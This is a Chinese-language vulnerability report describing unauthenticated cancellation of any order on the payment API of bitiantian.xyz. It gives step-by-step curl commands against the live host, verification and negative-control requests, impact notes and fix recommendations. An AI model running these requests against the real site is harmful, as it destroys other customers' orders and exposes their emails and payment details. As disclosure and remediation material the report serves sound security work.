# bitiantian.xyz POST /api/pay/orders/{订单号}/cancel 零鉴权取消任意订单（BOLA 写）

## 0. 一句话
订单取消接口不要求任何凭据（无 Cookie / 无 Authorization / 无 orderProof / 无签名），也不校验订单归属，空 body `{}` 即可把**任意订单号**的状态改为 `cancelled`、把 `payment.state` 置 `void`，并返回全量订单对象（含客户邮箱、金额、链上地址）。

## 1. 前置条件
- 目标公网可达：`https://bitiantian.xyz`。
- 无需账号、Cookie、Authorization、orderProof 或任何签名。
- 只需一个合法订单号：格式 `BTT` + 12 位大写字母数字（`BTT` + base36(毫秒) + 6 位随机，**不可枚举**）。订单号来源：查单页分享链接、客服对话、订单通知邮件、访问日志、Referer、或自行匿名建单。
- 信道：`curl -sS -k --noproxy '*'` 直连。该类站走平台/本机代理常出现响应改写或流量不录制，容易造成误判。
- **破坏性写操作**：仅在授权范围内、用自有单或明确授权的他人单验证；对第三方真实单只打一发并完整留证，不要批量。

## 2. 复现步骤

### 步骤 0：确认接口族与订单存在（基线）
```bash
H='https://bitiantian.xyz'
ORDER='BTTXXXXXXXXXXXX'          # 替换为真实订单号
curl -sS -k --noproxy '*' -w '\n[http=%{http_code}]\n' "$H/api/pay/orders/$ORDER"
```
期望：HTTP 200，返回订单全量对象，`status=pending`。此步同时证明订单详情本身零鉴权可读（详见 kb#27536）。

### 步骤 1（可选）：匿名自建一笔 pending 探针单
```bash
curl -sS -k --noproxy '*' "$H/api/pay/config"      # 取匿名下发的 orderProof
curl -sS -k --noproxy '*' -X POST "$H/api/pay/orders" \
  -H 'content-type: application/json' \
  -d '{"productId":"<在售商品id>","quantity":1,"method":"bsc","contact":"probe7@example.com","orderProof":"<上一步的 orderProof>"}'
```
期望 200，返回 `{"order":{"id":"BTT...","status":"pending","userId":null,...}}`。`userId:null` 说明订单不与账号绑定，归属仅靠请求体 contact。

### 步骤 2（主判据）：零凭据取消
```bash
curl -sS -k --noproxy '*' -X POST \
  "$H/api/pay/orders/$ORDER/cancel" \
  -H 'Content-Type: application/json' \
  -d '{}' \
  -w '\n[http=%{http_code}]\n'
```
命中响应（HTTP 200）：
```json
{"ok":true,"order":{"id":"BTT...","status":"cancelled","updatedAt":1794401792568,
 "payment":{"state":"void","updatedAt":1794401792568}, ...全量订单字段...}}
```

### 步骤 3：复核持久化（必做，排除响应伪造）
```bash
curl -sS -k --noproxy '*' "$H/api/pay/orders/$ORDER"
```
期望 `status=cancelled`、`payment.state=void`，且 `updatedAt` 与取消响应一致。

### 步骤 4（阳性加强）：换一个完全无关的订单号再打一次
选取创建时间/联系邮箱/商品与自己探针单都不同的另一合法订单号，重复步骤 0 + 步骤 2，期望同样 200 + cancelled + payment.void。这一步用于证明「任意对象写」而非「自有单特例」。

### 步骤 5（阴性对照，必做）
```bash
# a) 不存在的订单号 → 订单查找失败
curl -sS -k --noproxy '*' -X POST "$H/api/pay/orders/BTTZZZZZZZZZZZZZZZ/cancel" \
  -H 'Content-Type: application/json' -d '{}' -w '\n[http=%{http_code}]\n'
#    期望 404 {"error":"订单不存在"}（约 17 字节）

# b) 存在的订单 + 不存在的子动作 → 路由不存在
curl -sS -k --noproxy '*' -X POST "$H/api/pay/orders/$ORDER/zzz_nonexistent" \
  -H 'Content-Type: application/json' -d '{}' -w '\n[http=%{http_code}]\n'
#    期望 404 {"error":"not found"}（约 21 字节）

# c) 方法限定
curl -sS -k --noproxy '*' "$H/api/pay/orders/$ORDER/cancel" -w '\n[http=%{http_code}]\n'
#    期望 404 {"error":"not found"}（仅 POST）
```
两种 404 文案分属「订单查找失败」与「路由不存在」两层，证明 cancel 是真实按 ID 命中的写路由，不是 catch-all 兜底。

## 3. 判据（三条同时成立才报）
1. 完全不带 Cookie / Authorization / orderProof 的 `POST .../cancel`，body 为 `{}`，返回 **HTTP 200 + `ok:true` + `order.status=cancelled` + `payment.state=void`**；
2. 随后匿名 `GET /api/pay/orders/{id}` 复读，状态仍为 `cancelled`、`payment.state` 仍为 `void`（持久化，非响应层伪造）；
3. 换一个与自己无关的订单号（不同创建时间/邮箱）同样成功 → 任意对象访问控制验证写成立；
4. 阴性对照：不存在订单号 → 404 `{"error":"订单不存在"}`；存在订单+不存在子动作 → 404 `{"error":"not found"}`。

## 4. 常见失败原因 / 误判排除
- **404 `{"error":"订单不存在"}`**：订单号写错（必须大写、位数正确）或订单已被清理；先现场自建一单再测。
- **404 `{"error":"not found"}`**：路由已不存在（可能已修补删除）或方法不是 POST（GET 该路径同样 404）。
- **401 / 403 / 405**：目标已加鉴权/归属校验，或前置 WAF 拦截；换直连、核对 UA 后复测，不要直接判死。
- **200 但 status 未变**：可能只返回了 mock/只读响应，或修补后仅返回订单对象；必须以 `status=cancelled` + `payment.state=void` 且复读一致为准。
- **只对自己的单生效**：说明服务端只按订单号查库但业务上恰好自有单可取消；必须补步骤 4 的无关单号阳性，否则不能定级为 BOLA 写。
- **走代理后响应被改写 / 200 变 404**：一律加 `--noproxy '*'`，用 Python 时 `requests.Session().trust_env=False`；平台流量未录制不等于接口不可达。

## 5. 边界与同接口阴性结论（避免误报升级）
- **mass-assignment 不通**：`POST .../cancel` body 塞 `{"status":"paid","paid":true,"onchainPayment":{"txid":"0x...","confirmed":true}}` → 仍返回 `cancelled` + `payment.void`，`status/paid/onchainPayment` 全部被丢弃，**不能借此推成已付款**（不构成本目标的零支付交付）。
- **写入字段语义固定**：取消动作只把订单置 cancelled、payment 置 void，不能改金额、金额字段与 `isTest` 事后复查均不变（`totalPriceCny` 仍 125、`isTest` 仍 false）。
- **同前缀其余状态子动作全部 404 not found**（约 20 个，含 submit / confirm / paid / pay / status / verify / deliver / sync / onchain / close / refund / payment / payment-status / mark-paid / markpaid / pay-confirm / onchain-confirm / test / payment-test / complete / cdkey 等）——cancel 是该订单域除 `receipt` 之外唯一的匿名写入口。
- **订单对象自身的 PATCH / PUT / POST / DELETE `/api/pay/orders/{id}` 全部 404 not found**，事后 GET 复查状态未变 → 更新路由根本不存在，不存在可利用的通用字段写。
- **批量取消不存在**：`POST /api/pay/orders/cancel`（`{"id":...}` / `{"ids":[...]}`）→ 404 not found。
- **重复取消幂等**：第二次 POST 仍 200 `ok:true`，`updatedAt` 不再变化。
- **orderProof 不是该接口的令牌**：`?orderProof=` / `?token=` / `X-Order-Proof` / `Authorization: Bearer <proof>` 均不解锁额外字段，响应字节数与匿名基线一致。
- **前端可解释为何只有 cancel**：`/pay` 内联 JS 的 `api()` 调用点仅有 `GET /api/pay/config`、`POST /api/pay/orders`、`GET /api/pay/orders/{id}`、`POST /api/pay/orders/{id}/receipt`、`POST /api/pay/orders/{id}/cancel`（另有 `fetch('/api/pay/visit')`），cancel 就是官方唯一的状态写动作。

## 6. 影响
- 订单号 `BTT`+base36(毫秒)+6 位随机**不可枚举**，但订单详情接口零鉴权可读（kb#27536）、查单页只要求输入订单号，因此任一订单号一旦经分享链接、客服对话、订单通知邮件、日志或 Referer 曝光，任何匿名第三方即可：
  - 把该订单 `status` 改为 `cancelled`、`payment.state` 置 `void`，破坏 15 分钟付款保留窗口；
  - 在用户已付款但链上核验未完成时取消订单，可能干扰链上自动核验状态机（付款后订单已被第三方取消，形成状态冲突/人工对账成本）；
  - 响应回吐全量订单对象（客户邮箱、金额、链上地址），叠加读接口形成完整 PII 面。
- 仅造成业务状态破坏，不获取数据、不提升权限、不下发凭据，故定 **medium**。

## 7. 修复建议
1. `cancel` 必须绑定会话/订单归属：订单创建时写入 `userId` 或服务端签发与订单号绑定的 `orderProof`，取消时校验二者一致。
2. 加状态机前置条件：仅 `pending` 且未支付的本人订单可取消；已付款/核验中的订单禁止匿名取消。
3. 取消响应只返回最小字段（`id`/`status`），不要回吐全量订单对象。
4. 若业务确实需要匿名取消，使用一次性、带过期时间且与订单号绑定的签名 token（HMAC），而不是裸订单号。